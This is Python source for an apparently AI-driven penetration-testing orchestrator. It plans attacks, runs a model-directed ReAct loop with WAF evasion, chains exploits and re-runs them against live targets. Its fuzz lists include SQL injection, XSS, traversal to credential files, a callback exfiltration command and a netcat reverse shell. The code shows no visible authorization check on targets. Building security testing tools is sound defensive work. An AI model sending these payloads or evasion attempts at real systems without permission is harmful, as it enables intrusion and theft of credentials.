"""Core scan orchestration module for the Phantom pentesting pipeline.

Coordinates the complete workflow: reconnaissance, vulnerability analysis, exploitation, and report generation.
Every event is streamed live to Convex for real-time dashboard updates.
"""

import asyncio
import os
import re
import time
import json
import traceback
import httpx
from datetime import datetime
from urllib.parse import urlparse

from dotenv import load_dotenv
load_dotenv(os.path.join(os.path.dirname(__file__), '..', '.env'))

from recon import black_box_recon, AttackSurface
from convex_client import emit_scan_event, create_scan_record, update_scan_record
from sandbox import daytona_manager
from memory import scan_memory
from alerts import send_critical_alert, send_report
from bedrock_client import call_haiku, call_sonnet, ReActSession
from sandbox_exploit import run_sandbox_exploit
from proof_agent import ProofAgent


def _extract_json(text: str) -> dict | None:
    """Parse out the first well-formed JSON object from a string, even when multiple JSON fragments are present."""
    # Locate JSON blocks by tracking balanced curly braces
    depth = 0
    start = None
    for i, ch in enumerate(text):
        if ch == '{':
            if depth == 0:
                start = i
            depth += 1
        elif ch == '}':
            depth -= 1
            if depth == 0 and start is not None:
                candidate = text[start:i + 1]
                try:
                    return json.loads(candidate)
                except json.JSONDecodeError:
                    # Strip out control characters and retry
                    cleaned = re.sub(r'[\x00-\x1f\x7f]', ' ', candidate)
                    try:
                        return json.loads(cleaned)
                    except json.JSONDecodeError:
                        start = None
                        continue
    return None


def _extract_json_array(text: str) -> list | None:
    """Parse out the first well-formed JSON array from a string."""
    depth = 0
    start = None
    for i, ch in enumerate(text):
        if ch == '[':
            if depth == 0:
                start = i
            depth += 1
        elif ch == ']':
            depth -= 1
            if depth == 0 and start is not None:
                candidate = text[start:i + 1]
                try:
                    result = json.loads(candidate)
                    if isinstance(result, list):
                        return result
                except json.JSONDecodeError:
                    cleaned = re.sub(r'[\x00-\x1f\x7f]', ' ', candidate)
                    try:
                        result = json.loads(cleaned)
                        if isinstance(result, list):
                            return result
                    except json.JSONDecodeError:
                        start = None
                        continue
    return None


async def _resilient_request(client: httpx.AsyncClient, method: str, url: str,
                              max_retries: int = 2, **kwargs) -> httpx.Response | None:
    """Send an HTTP request with automatic retries for transient errors (429, 502, 503, 504)."""
    kwargs.setdefault("timeout", 10)
    for attempt in range(max_retries + 1):
        try:
            resp = await client.request(method, url, **kwargs)
            if resp.status_code == 429 and attempt < max_retries:
                retry_after = float(resp.headers.get("retry-after", "2"))
                await asyncio.sleep(min(retry_after, 5))
                continue
            if resp.status_code in (502, 503, 504) and attempt < max_retries:
                await asyncio.sleep(1 * (attempt + 1))
                continue
            return resp
        except (httpx.ConnectError, httpx.ReadTimeout, httpx.ConnectTimeout) as e:
            if attempt < max_retries:
                await asyncio.sleep(1 * (attempt + 1))
                continue
            return None
        except Exception:
            return None
    return None


SEVERITY_WEIGHTS = {"critical": 20, "high": 10, "medium": 5, "low": 2}


class ScanState:
    """Shared mutable state accessible by all concurrent analyzers for live status tracking."""
    def __init__(self, scan_id: str, target_url: str):
        self.scan_id = scan_id
        self.target_url = target_url
        self.confirmed_vulns: list = []
        self.risk_score: int = 0
        self.raw_evidence: list = []  # Unprocessed HTTP evidence used when building reports
        self._lock = asyncio.Lock()
        # Feature 6: Intel Board — live inter-agent communication channel
        self.intel_board: list[dict] = []
        self._intel_lock = asyncio.Lock()
        # Feature 15: Inter-agent task assignment
        self.task_queue: list[dict] = []
        self._task_lock = asyncio.Lock()
        # Feature 17: Self-directed scope broadening
        self.expanded_targets: list[str] = []
        # Record which attack techniques succeeded or failed for future reference
        self.technique_results: list[dict] = []

    async def post_intel(self, from_agent: str, intel_type: str, data: dict, scan_id: str):
        """Publish intelligence to the shared board. Supported types: credentials, internal_endpoint, leaked_data, session_token, tech_detail"""
        async with self._intel_lock:
            entry = {"from": from_agent, "type": intel_type, "data": data, "timestamp": time.time()}
            self.intel_board.append(entry)
            await emit_scan_event(scan_id, "intel_shared", entry, time.time() * 1000)

    def get_intel(self, intel_type: str | None = None) -> list[dict]:
        """Retrieve intelligence entries from the board, with optional type filtering."""
        if intel_type:
            return [i for i in self.intel_board if i["type"] == intel_type]
        return list(self.intel_board)

    async def delegate_task(self, from_agent: str, to_agent: str, task: str, context: dict, scan_id: str):
        """Assign a task from one agent to another through the shared task queue."""
        async with self._task_lock:
            entry = {
                "from": from_agent, "to": to_agent, "task": task,
                "context": context, "status": "pending", "timestamp": time.time()
            }
            self.task_queue.append(entry)
            await emit_scan_event(scan_id, "task_delegated", entry, time.time() * 1000)

    def get_pending_tasks(self, agent_name: str) -> list[dict]:
        """Retrieve all unfinished tasks assigned to a particular agent."""
        return [t for t in self.task_queue if t["to"] == agent_name and t["status"] == "pending"]

    def complete_task(self, task: dict):
        """Flag a delegated task as finished."""
        task["status"] = "completed"

    def record_technique(self, technique: str, target_type: str, success: bool, details: str):
        """Log the outcome of an attack technique for future reference in technique memory."""
        self.technique_results.append({
            "technique": technique, "target_type": target_type,
            "success": success, "details": details, "timestamp": time.time()
        })

    async def add_vuln(self, vuln: dict, email: str | None = None):
        """Register a verified vulnerability and broadcast events right away."""
        async with self._lock:
            self.confirmed_vulns.append(vuln)
            severity = vuln.get("severity", "medium")
            self.risk_score = min(100, self.risk_score + SEVERITY_WEIGHTS.get(severity, 2))

            await emit_scan_event(self.scan_id, "vuln_confirmed", vuln, time.time() * 1000)
            await emit_scan_event(self.scan_id, "risk_score_update", {
                "score": self.risk_score
            }, time.time() * 1000)

            # Re-execute the confirmed exploit against the live target
            if vuln.get("category") in ("Injection", "XSS", "Auth", "SSRF", "IDOR"):
                asyncio.create_task(run_sandbox_exploit(self.scan_id, vuln, self.target_url))

            # Dispatch AgentMail notification for critical/high severity
            if severity in ("critical", "high") and email:
                try:
                    await send_critical_alert(vuln, email)
                except Exception as e:
                    print(f"[alert-error] {e}")


async def _emit_agent_message(scan_id: str, from_agent: str, to_agent: str, message: str, message_type: str):
    """Broadcast an inter-agent message event for display in the frontend arena."""
    await emit_scan_event(scan_id, "agent_message", {
        "from": from_agent,
        "to": to_agent,
        "message": message,
        "messageType": message_type,
    }, time.time() * 1000)


async def _claude_analyze(scan_id: str, category: str, test_results: list, state: ScanState, email: str):
    """Leverage Claude to perform intelligent analysis of HTTP test results and identify vulnerabilities."""
    if not test_results:
        return

    # Preserve raw evidence for use during report creation
    async with state._lock:
        state.raw_evidence.append({
            "category": category,
            "test_count": len(test_results),
            "results": test_results[:20],  # Keep top 20 per category
        })

    results_str = json.dumps(test_results[:30], indent=2, default=str)[:12000]

    system = """You are a vulnerability analysis engine for black-box penetration testing.
Examine the HTTP test results provided below. Specifically search for:
- SQL error strings, stack traces, or leaked database error messages
- User input reflected in HTML responses without sanitization (potential XSS)
- Unexpected status codes (e.g., 200 on authentication bypass attempts, 500 on injection payloads)
- Variations in response size or timing that indicate blind injection possibilities
- Exposed sensitive information (email addresses, tokens, internal file paths)
- Absent security mechanisms (no rate limiting, insufficient authentication)
- SSRF signals (internal IP addresses in responses, cloud metadata exposure)
- IDOR patterns (unauthorized access to other users' resources via predictable IDs)

Respond with ONLY a JSON array of verified vulnerabilities. Every object must include:
- vulnType: string (e.g. "SQL Injection", "Reflected XSS", "IDOR")
- severity: "critical" | "high" | "medium" | "low"
- endpoint: string (the tested path)
- method: "GET" | "POST"
- payload: string (the input that was submitted)
- proof: string (your rationale for confirming this vulnerability — reference specific response data)
- cwe: string (e.g. "CWE-89")

If no vulnerabilities can be confirmed, return [].
Be strict — only flag genuine issues backed by concrete evidence. Do not speculate."""

    prompt = f"Review these {category} test results collected during a black-box penetration test:\n\n{results_str}"

    try:
        await emit_scan_event(scan_id, "claude_reasoning", {
            "analyzer": category,
            "phase": "analyzing",
            "message": f"Claude evaluating {len(test_results)} {category} test results...",
        }, time.time() * 1000)

        raw = await asyncio.to_thread(call_haiku, prompt, system)

        # Emit the reasoning text that precedes the JSON output
        reasoning_text = raw.split("[")[0].strip() if "[" in raw else ""
        if reasoning_text and len(reasoning_text) > 20:
            await emit_scan_event(scan_id, "claude_reasoning", {
                "analyzer": category,
                "phase": "reasoning",
                "message": reasoning_text[:500],
            }, time.time() * 1000)

        # Pull the JSON array out of the response
        vulns = _extract_json_array(raw)
        if not vulns:
            await emit_scan_event(scan_id, "claude_reasoning", {
                "analyzer": category,
                "phase": "complete",
                "message": f"No vulnerabilities identified during {category} analysis.",
            }, time.time() * 1000)
            return
        if not isinstance(vulns, list):
            return

        await emit_scan_event(scan_id, "claude_reasoning", {
            "analyzer": category,
            "phase": "complete",
            "message": f"Claude verified {len(vulns)} {category} finding(s)." if vulns else f"No {category} vulnerabilities identified.",
            "findingCount": len(vulns),
        }, time.time() * 1000)

        for v in vulns:
            if not isinstance(v, dict):
                continue
            if not v.get("vulnType") or not v.get("endpoint"):
                continue
            await state.add_vuln({
                "vulnType": v.get("vulnType", category),
                "category": category,
                "severity": v.get("severity", "medium"),
                "endpoint": v.get("endpoint", ""),
                "method": v.get("method", "GET"),
                "payload": v.get("payload", ""),
                "proof": v.get("proof", "AI-detected vulnerability"),
                "cwe": v.get("cwe", ""),
            }, email)

            await _emit_agent_message(scan_id, f"{category} Analyzer", "Report Agent",
                f"Confirmed {v.get('severity', 'medium').upper()} {v.get('vulnType', category)} at {v.get('endpoint', '?')}",
                "alert")

    except Exception as e:
        print(f"[claude-analyze-{category}] Error: {e}")
        traceback.print_exc()


async def _verify_findings(scan_id: str, state: ScanState, target_url: str):
    """Feature 5: Finding Verification — a secondary agent attempts to reproduce each vulnerability using an alternative payload."""
    vulns = state.confirmed_vulns
    if not vulns:
        return

    await emit_scan_event(scan_id, "verification_started", {
        "total": len(vulns),
    }, time.time() * 1000)

    sem = asyncio.Semaphore(5)

    async def verify_one(idx: int, vuln: dict):
        async with sem:
            try:
                vuln_type = vuln.get("vulnType", "")
                endpoint = vuln.get("endpoint", "")
                original_payload = vuln.get("payload", "")
                method = vuln.get("method", "GET")

                # Request a different payload from Claude to cross-check the finding
                system = "You are a security testing helper. Produce ONE alternative payload to confirm a vulnerability. Return ONLY JSON: {\"variant_payload\": \"...\"}"
                prompt = f"Create a variant payload for {vuln_type} targeting {endpoint}. Original payload was: {original_payload}"

                raw = await asyncio.to_thread(call_haiku, prompt, system)
                variant_data = _extract_json(raw)
                if not variant_data:
                    vuln["verification"] = "unverified"
                    return
                variant_payload = variant_data.get("variant_payload", "")
                if not variant_payload:
                    vuln["verification"] = "unverified"
                    return

                # Execute the variant payload
                full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"
                async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                             headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
                    if method.upper() == "POST":
                        resp = await client.post(full_url, data={"payload": variant_payload}, timeout=10)
                    else:
                        resp = await client.get(full_url, params={"q": variant_payload}, timeout=10)

                    # Basic validation: look for meaningful indicators in the response
                    variant_succeeded = False
                    body = resp.text.lower()
                    if vuln.get("cwe") == "CWE-89" and any(ind in body for ind in ["sql", "error", "syntax"]):
                        variant_succeeded = True
                    elif vuln.get("cwe") == "CWE-79" and variant_payload.lower() in body:
                        variant_succeeded = True
                    elif resp.status_code == 200 and vuln.get("cwe") in ("CWE-639", "CWE-918"):
                        variant_succeeded = True

                    confidence = "double-verified" if variant_succeeded else "single-verified"
                    vuln["verification"] = confidence

                    await emit_scan_event(scan_id, "verification_result", {
                        "vuln_index": idx,
                        "original_payload": str(original_payload)[:100],
                        "variant_payload": str(variant_payload)[:100],
                        "variant_succeeded": variant_succeeded,
                        "confidence": confidence,
                    }, time.time() * 1000)

            except Exception as e:
                print(f"[verify-error] vuln {idx}: {e}")
                vuln["verification"] = "unverified"

    tasks = [verify_one(i, v) for i, v in enumerate(vulns[:10])]
    await asyncio.gather(*tasks, return_exceptions=True)

    verified = sum(1 for v in vulns if v.get("verification") == "double-verified")
    await emit_scan_event(scan_id, "agent_thought", {
        "thought": f"Verification finished: {verified}/{len(vulns[:10])} confirmed with variant payloads"
    }, time.time() * 1000)


async def _attempt_exploit_chains(scan_id: str, state: ScanState, target_url: str):
    """Feature 2: Multi-step Exploit Chains — link confirmed vulnerabilities into sequential attack paths."""
    vulns = state.confirmed_vulns
    if len(vulns) < 2:
        return

    try:
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Examining {len(vulns)} vulnerabilities for potential exploit chain combinations..."
        }, time.time() * 1000)

        vulns_summary = json.dumps([{
            "index": i, "type": v.get("vulnType"), "endpoint": v.get("endpoint"),
            "method": v.get("method"), "severity": v.get("severity"), "payload": str(v.get("payload", ""))[:100]
        } for i, v in enumerate(vulns)], default=str)[:8000]

        system = """You are an exploit chaining expert. Given a set of confirmed vulnerabilities, determine sequences where exploiting one vulnerability unlocks or amplifies another (e.g., auth bypass leading to IDOR, SSRF enabling data extraction).

Return ONLY a JSON array (or [] if no chains are feasible):
[{"chain_name": "name", "steps": [{"vuln_index": 0, "action": "what to do", "expected_output": "what we get", "uses_output_from": null}], "impact": "what the chain achieves"}]

Only suggest chains that are logically coherent. Maximum 3 chains."""

        prompt = f"Identify exploit chains among these vulnerabilities:\n{vulns_summary}"
        raw = await asyncio.to_thread(call_haiku, prompt, system)

        chains = _extract_json_array(raw)
        if not chains or not isinstance(chains, list):
            return

        for chain in chains[:3]:
            chain_name = chain.get("chain_name", "Unknown Chain")
            steps = chain.get("steps", [])
            impact = chain.get("impact", "")

            await emit_scan_event(scan_id, "chain_started", {
                "chain_name": chain_name, "step_count": len(steps), "impact": impact,
            }, time.time() * 1000)

            chain_succeeded = True
            for step_idx, step in enumerate(steps):
                vuln_idx = step.get("vuln_index", 0)
                action = step.get("action", "")

                await emit_scan_event(scan_id, "chain_step", {
                    "chain_name": chain_name, "step_index": step_idx,
                    "vuln_index": vuln_idx, "action": action,
                    "status": "executing",
                }, time.time() * 1000)

                # Run this step against the actual target
                try:
                    if vuln_idx < len(vulns):
                        vuln = vulns[vuln_idx]
                        endpoint = vuln.get("endpoint", "")
                        full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"
                        method = vuln.get("method", "GET")
                        payload = vuln.get("payload", "")

                        async with httpx.AsyncClient(follow_redirects=True, timeout=12) as client:
                            if method.upper() == "POST":
                                resp = await client.post(full_url, data={"payload": payload}, timeout=10)
                            else:
                                resp = await client.get(full_url, params={"q": payload}, timeout=10)

                            step_success = resp.status_code in (200, 201, 301, 302)
                            await emit_scan_event(scan_id, "chain_step", {
                                "chain_name": chain_name, "step_index": step_idx,
                                "vuln_index": vuln_idx, "action": action,
                                "status": "success" if step_success else "failed",
                                "http_status": resp.status_code,
                            }, time.time() * 1000)

                            if not step_success:
                                chain_succeeded = False
                                break
                except Exception as e:
                    chain_succeeded = False
                    await emit_scan_event(scan_id, "chain_step", {
                        "chain_name": chain_name, "step_index": step_idx,
                        "status": "failed", "error": str(e)[:100],
                    }, time.time() * 1000)
                    break

            await emit_scan_event(scan_id, "chain_complete", {
                "chain_name": chain_name, "success": chain_succeeded, "impact": impact,
            }, time.time() * 1000)

            if chain_succeeded:
                await state.add_vuln({
                    "vulnType": f"Exploit Chain: {chain_name}",
                    "severity": "critical",
                    "endpoint": "Multiple endpoints",
                    "method": "CHAIN",
                    "payload": f"{len(steps)}-step chain",
                    "proof": f"Chain succeeded: {impact}",
                    "cwe": "CWE-284",
                })

    except Exception as e:
        print(f"[chain-error] {e}")
        traceback.print_exc()


async def _plan_attack_strategy(scan_id: str, attack_surface: AttackSurface, state: ScanState):
    """Feature 1: Adaptive Attack Planner — Claude selects which analyzers to execute and determines their priority order."""
    all_analyzers = [
        ("Injection", _analyze_injection),
        ("XSS", _analyze_xss),
        ("Auth", _analyze_auth),
        ("SSRF", _analyze_ssrf),
        ("IDOR", _analyze_idor),
        ("Architecture", _analyze_architecture),
        ("Open Redirect", _analyze_open_redirect),
        ("XXE", _analyze_xxe),
        ("Prototype Pollution", _analyze_prototype_pollution),
    ]

    try:
        # Prepare a condensed attack surface overview for Claude
        summary = {
            "endpoint_count": len(attack_surface.endpoints),
            "form_count": len(attack_surface.forms),
            "auth_flow_count": len(attack_surface.auth_flows),
            "api_route_count": len(attack_surface.api_routes),
            "tech_stack": attack_surface.tech_stack,
            "has_url_params": any(
                any(p.lower() in ("url", "link", "redirect", "callback", "src", "href")
                    for p in ep.get("params", []))
                for ep in attack_surface.endpoints
            ),
            "has_sequential_ids": any(re.search(r'/\d+', ep.get("path", "")) for ep in attack_surface.endpoints),
            "param_names": list(set(
                p for ep in attack_surface.endpoints for p in ep.get("params", [])
            ))[:20],
            "sample_paths": [ep.get("path", "/") for ep in attack_surface.endpoints[:15]],
        }

        system = """You are an offensive security strategist for a black-box penetration test. Based on the attack surface summary provided, determine which analyzers should be executed and rank them by priority. Available analyzers: Injection, XSS, Auth, SSRF, IDOR, Architecture, Open Redirect, XXE, Prototype Pollution.

Return ONLY a JSON object:
{"analyzers": [{"name": "AnalyzerName", "priority": 1, "reasoning": "why"}], "skipped": [{"name": "AnalyzerName", "reason": "why skip"}]}

Guidelines:
- Always include Architecture (lightweight, relies solely on AI reasoning)
- Skip SSRF if there are no URL-accepting parameters and no proxy/redirect/callback paths
- Skip Auth if no authentication flows were discovered
- Skip IDOR if no sequential ID patterns exist in paths
- Skip XXE if no XML content types are present and no upload/import/parse endpoints exist
- Skip Prototype Pollution if the tech stack is not JavaScript/Node.js
- Skip Open Redirect if no redirect/callback parameters were found
- Rank analyzers by their likelihood of discovering vulnerabilities given this particular surface"""

        prompt = f"Devise an attack strategy for the following surface:\n{json.dumps(summary, default=str)}"

        raw = await asyncio.to_thread(call_haiku, prompt, system)
        plan = _extract_json(raw)
        if not plan:
            raise ValueError("No JSON in response")

        planned = plan.get("analyzers", [])
        skipped = plan.get("skipped", [])

        # Broadcast strategy decision events
        await emit_scan_event(scan_id, "strategy_planned", {
            "analyzers": planned, "skipped": skipped,
        }, time.time() * 1000)

        for item in planned:
            await emit_scan_event(scan_id, "strategy_reasoning", {
                "analyzer": item.get("name"), "priority": item.get("priority"),
                "reasoning": item.get("reasoning", ""),
            }, time.time() * 1000)

        # Construct a filtered and priority-sorted list of analyzers
        planned_names = {a["name"] for a in planned}
        name_to_fn = {name: fn for name, fn in all_analyzers}
        result = []
        for item in sorted(planned, key=lambda x: x.get("priority", 99)):
            name = item["name"]
            if name in name_to_fn:
                result.append((name, name_to_fn[name]))

        # Append any analyzers that were neither planned nor explicitly skipped
        for name, fn in all_analyzers:
            if name not in planned_names and name not in {s["name"] for s in skipped}:
                result.append((name, fn))

        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Attack strategy set: executing {len(result)} analyzers, bypassing {len(skipped)}"
        }, time.time() * 1000)

        return result

    except Exception as e:
        print(f"[planner-error] {e}, falling back to all analyzers")
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Strategy planner encountered an error ({str(e)[:50]}), defaulting to all analyzers"
        }, time.time() * 1000)
        return all_analyzers


async def _react_attack_loop(scan_id: str, analyzer_name: str, target_url: str,
                              attack_surface: AttackSurface, state: ScanState, email: str):
    """Feature 11: ReAct Attack Loop — iterative Observe, Think, Act cycle for each analyzer.

    Rather than relying on a static payload list, Claude dynamically chooses the next action
    based on prior observations. Every analyzer is allowed up to 8 turns of self-directed exploration.
    """
    REACT_SYSTEM = f"""You are a skilled red team operator conducting a {analyzer_name} assessment against a web application.
You follow a ReAct (Observe, Think, Act) loop. On each turn, you review observations from your last action
and determine your next move.

Available actions (respond with ONLY valid JSON):
- {{"action": "HTTP", "method": "GET|POST|PUT|DELETE", "path": "/endpoint", "params": {{}}, "headers": {{}}, "body": {{}}, "reasoning": "why"}}
- {{"action": "ESCALATE", "technique": "name", "payload": "...", "target": "/endpoint", "method": "POST", "reasoning": "why this escalation"}}
- {{"action": "FUZZ", "path": "/endpoint", "param": "paramname", "wordlist": "sqli|xss|traversal|cmdi", "reasoning": "why fuzz this"}}
- {{"action": "STOP", "reasoning": "why stop", "findings_summary": "what was found"}}

Guidelines:
- Begin by testing the most promising endpoints from the attack surface
- On a 403 response, attempt WAF evasion techniques (encoding, header manipulation, method switching)
- When you encounter an error, investigate further — error messages leak valuable details
- If a technique shows partial success, escalate it (e.g., blind SQLi to time-based to UNION-based)
- Document EVERY noteworthy observation — even unsuccessful attempts provide useful intelligence
- After 2-3 unproductive attempts on a single endpoint, move on to the next target
- STOP once you have exhausted all productive avenues or confirmed a vulnerability

Target: {target_url}
"""

    # Assemble initial context from the attack surface data
    endpoints_summary = json.dumps([
        {"path": ep.get("path"), "method": ep.get("method", "GET"), "params": ep.get("params", []),
         "status": ep.get("statusCode")}
        for ep in attack_surface.endpoints[:20]
    ], default=str)

    forms_summary = json.dumps([
        {"action": f.get("action"), "fields": [fi.get("name") if isinstance(fi, dict) else fi for fi in f.get("fields", [])]}
        for f in attack_surface.forms[:10]
    ], default=str)

    intel = state.get_intel()
    intel_summary = json.dumps(intel[:5], default=str) if intel else "No intel shared yet."

    # Consult technique memory for previously effective approaches
    tech_stack = json.dumps(attack_surface.tech_stack, default=str)
    technique_memory = ""
    try:
        recalled = await asyncio.to_thread(
            call_haiku,
            f"For the tech stack {tech_stack}, which {analyzer_name} techniques tend to be most successful? Keep it concise, 3-5 bullet points.",
            "You are a penetration testing technique consultant. Provide practical, actionable technique suggestions."
        )
        technique_memory = recalled
        await emit_scan_event(scan_id, "technique_recalled", {
            "analyzer": analyzer_name, "techniques": recalled[:300],
        }, time.time() * 1000)
    except Exception:
        pass

    initial_prompt = f"""Attack Surface:
Endpoints: {endpoints_summary[:3000]}
Forms: {forms_summary[:2000]}
Intel from other agents: {intel_summary[:1000]}
Tech Stack: {tech_stack}
{f'Technique memory: {technique_memory[:500]}' if technique_memory else ''}

Start your {analyzer_name} assessment. What is your opening move?"""

    session = ReActSession(system=REACT_SYSTEM, model="haiku", max_turns=8)

    try:
        response = await asyncio.to_thread(session.send, initial_prompt)
    except Exception as e:
        print(f"[react-{analyzer_name}] Initial turn failed: {e}")
        return

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        for turn in range(8):
            try:
                # Interpret Claude's chosen action
                action_data = _extract_json(response)
                if not action_data:
                    break
                action_type = action_data.get("action", "STOP")
                reasoning = action_data.get("reasoning", "")

                await emit_scan_event(scan_id, "react_thought", {
                    "analyzer": analyzer_name, "turn": turn + 1,
                    "reasoning": reasoning[:300], "action_type": action_type,
                }, time.time() * 1000)

                if action_type == "STOP":
                    summary = action_data.get("findings_summary", "")
                    if summary:
                        await emit_scan_event(scan_id, "react_observation", {
                            "analyzer": analyzer_name, "turn": turn + 1,
                            "observation": f"Agent stopped: {summary[:200]}",
                        }, time.time() * 1000)
                    break

                elif action_type == "HTTP":
                    method = action_data.get("method", "GET").upper()
                    path = action_data.get("path", "/")
                    params = action_data.get("params", {})
                    body = action_data.get("body", {})
                    headers = action_data.get("headers", {})
                    full_url = path if path.startswith("http") else f"{target_url.rstrip('/')}{path}"

                    await emit_scan_event(scan_id, "react_action", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "action": "HTTP", "method": method, "path": path,
                    }, time.time() * 1000)

                    t_start = time.time()
                    try:
                        req_headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
                        req_headers.update(headers)
                        if method in ("POST", "PUT", "PATCH"):
                            resp = await client.request(method, full_url, json=body or params, headers=req_headers, timeout=10)
                        else:
                            resp = await client.request(method, full_url, params=params, headers=req_headers, timeout=10)
                        t_dur = (time.time() - t_start) * 1000

                        # Attempt WAF evasion when blocked with 403
                        if resp.status_code == 403:
                            payload_str = json.dumps(body or params, default=str)[:100]
                            bypass_resp = await _waf_bypass(scan_id, client, path, full_url, method, payload_str, analyzer_name, state)
                            if bypass_resp:
                                resp = bypass_resp

                        body_text = resp.text[:2000]
                        observation = f"HTTP {resp.status_code} | Content-Type: {resp.headers.get('content-type', '?')} | Size: {len(resp.text)} bytes\nHeaders: {dict(list(resp.headers.items())[:10])}\nBody preview: {body_text[:1000]}"

                        await _emit_http_request(scan_id, method, path, resp.status_code, t_dur, f"ReAct-{analyzer_name}", "")

                        # Log the technique outcome
                        state.record_technique(
                            f"{method} {path}", analyzer_name,
                            resp.status_code not in (403, 404, 405),
                            f"Status: {resp.status_code}"
                        )

                    except Exception as e:
                        observation = f"REQUEST FAILED: {str(e)[:200]}"

                    await emit_scan_event(scan_id, "react_observation", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "observation": observation[:300],
                    }, time.time() * 1000)

                    response = await asyncio.to_thread(session.inject_observation, observation)

                elif action_type == "ESCALATE":
                    technique = action_data.get("technique", "")
                    payload = action_data.get("payload", "")
                    target_path = action_data.get("target", "/")
                    method = action_data.get("method", "POST").upper()
                    full_url = target_path if target_path.startswith("http") else f"{target_url.rstrip('/')}{target_path}"

                    await emit_scan_event(scan_id, "react_escalation", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "technique": technique, "target": target_path,
                    }, time.time() * 1000)

                    await _emit_attempt(scan_id, target_path, method, f"ReAct-{technique}", payload)

                    try:
                        if method in ("POST", "PUT", "PATCH"):
                            resp = await client.request(method, full_url, data={"payload": payload}, timeout=10)
                        else:
                            resp = await client.request(method, full_url, params={"q": payload}, timeout=10)

                        body_text = resp.text[:2000]
                        observation = f"ESCALATION result: HTTP {resp.status_code} | Size: {len(resp.text)}\nBody: {body_text[:1000]}"

                        state.record_technique(technique, analyzer_name, resp.status_code == 200, f"{resp.status_code}")

                        # Look for vulnerability signatures in the response
                        vuln_found = False
                        body_lower = resp.text.lower()
                        if analyzer_name == "Injection" and any(ind in body_lower for ind in ["sql syntax", "mysql", "sqlite", "postgresql", "database error"]):
                            vuln_found = True
                            await state.add_vuln({
                                "vulnType": f"SQL Injection ({technique})", "severity": "critical",
                                "endpoint": target_path, "method": method, "payload": payload,
                                "proof": f"ReAct escalation: {technique} triggered SQL error (HTTP {resp.status_code})",
                                "cwe": "CWE-89",
                            }, email)
                        elif analyzer_name == "XSS" and payload.lower() in body_lower and "text/html" in resp.headers.get("content-type", ""):
                            vuln_found = True
                            await state.add_vuln({
                                "vulnType": f"XSS ({technique})", "severity": "high",
                                "endpoint": target_path, "method": method, "payload": payload,
                                "proof": f"ReAct escalation: {technique} payload reflected unescaped",
                                "cwe": "CWE-79",
                            }, email)

                        if vuln_found:
                            observation += "\n*** VULNERABILITY CONFIRMED ***"

                    except Exception as e:
                        observation = f"ESCALATION FAILED: {str(e)[:200]}"

                    response = await asyncio.to_thread(session.inject_observation, observation)

                elif action_type == "FUZZ":
                    fuzz_path = action_data.get("path", "/")
                    fuzz_param = action_data.get("param", "q")
                    wordlist_type = action_data.get("wordlist", "sqli")
                    full_url = fuzz_path if fuzz_path.startswith("http") else f"{target_url.rstrip('/')}{fuzz_path}"

                    FUZZ_LISTS = {
                        "sqli": ["' OR 1=1--", "' UNION SELECT NULL--", "1' AND '1'='1", "'; DROP TABLE--", "1 OR 1=1", "admin'--",
                                 "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
                                 "' OR ''='", "1' ORDER BY 1--", "' HAVING 1=1--"],
                        "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)", "<svg/onload=alert(1)>",
                                "<details open ontoggle=alert(1)>", "'-alert(1)-'", "<img src=x onerror=alert`1`>"],
                        "traversal": ["../../../etc/passwd", "..\\..\\..\\windows\\system32\\config\\sam", "....//....//etc/passwd",
                                      "..%252f..%252f..%252fetc/passwd", "..%c0%af..%c0%af..%c0%afetc/passwd", "/proc/self/environ"],
                        "cmdi": ["; ls", "| cat /etc/passwd", "$(whoami)", "`id`", "; ping -c 1 127.0.0.1",
                                 "|| curl http://phantom.callback/$(whoami)", "&& cat /etc/shadow", "| nc -e /bin/sh 127.0.0.1 4444"],
                        "nosql": ['{"$gt":""}', '{"$ne":""}', '{"$regex":".*"}', '{"$where":"1==1"}', 'true, $where: "1 == 1"'],
                        "ssti": ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config}}", "{{self.__class__.__mro__}}"],
                    }
                    payloads = FUZZ_LISTS.get(wordlist_type, FUZZ_LISTS["sqli"])

                    await emit_scan_event(scan_id, "react_action", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "action": "FUZZ", "path": fuzz_path, "wordlist": wordlist_type,
                        "payload_count": len(payloads),
                    }, time.time() * 1000)

                    fuzz_results = []
                    for p in payloads:
                        try:
                            resp = await client.get(full_url, params={fuzz_param: p}, timeout=8)
                            fuzz_results.append(f"  {p[:40]} → HTTP {resp.status_code} ({len(resp.text)} bytes)")
                            if resp.status_code >= 500:
                                fuzz_results[-1] += " *** SERVER ERROR ***"
                        except Exception:
                            fuzz_results.append(f"  {p[:40]} → TIMEOUT/ERROR")

                    observation = f"FUZZ results for {fuzz_path} ({wordlist_type}):\n" + "\n".join(fuzz_results)

                    await emit_scan_event(scan_id, "react_observation", {
                        "analyzer": analyzer_name, "turn": turn + 1,
                        "observation": observation[:300],
                    }, time.time() * 1000)

                    response = await asyncio.to_thread(session.inject_observation, observation)

                else:
                    break

            except (json.JSONDecodeError, KeyError) as e:
                print(f"[react-{analyzer_name}] Parse error on turn {turn}: {e}")
                break
            except Exception as e:
                print(f"[react-{analyzer_name}] Turn {turn} error: {e}")
                break


async def _iterative_deepening(scan_id: str, state: ScanState, attack_surface: AttackSurface,
                                target_url: str, email: str):
    """Feature 12: Iterative Deepening — multi-pass scanning where Claude identifies targets for further investigation.

    Following the initial analyzer pass, Claude examines all findings and observations
    to pinpoint areas deserving deeper scrutiny (anomalous responses, partial vulnerabilities,
    error patterns that hint at additional exploitation opportunities).
    """
    if not state.confirmed_vulns and not state.raw_evidence:
        return

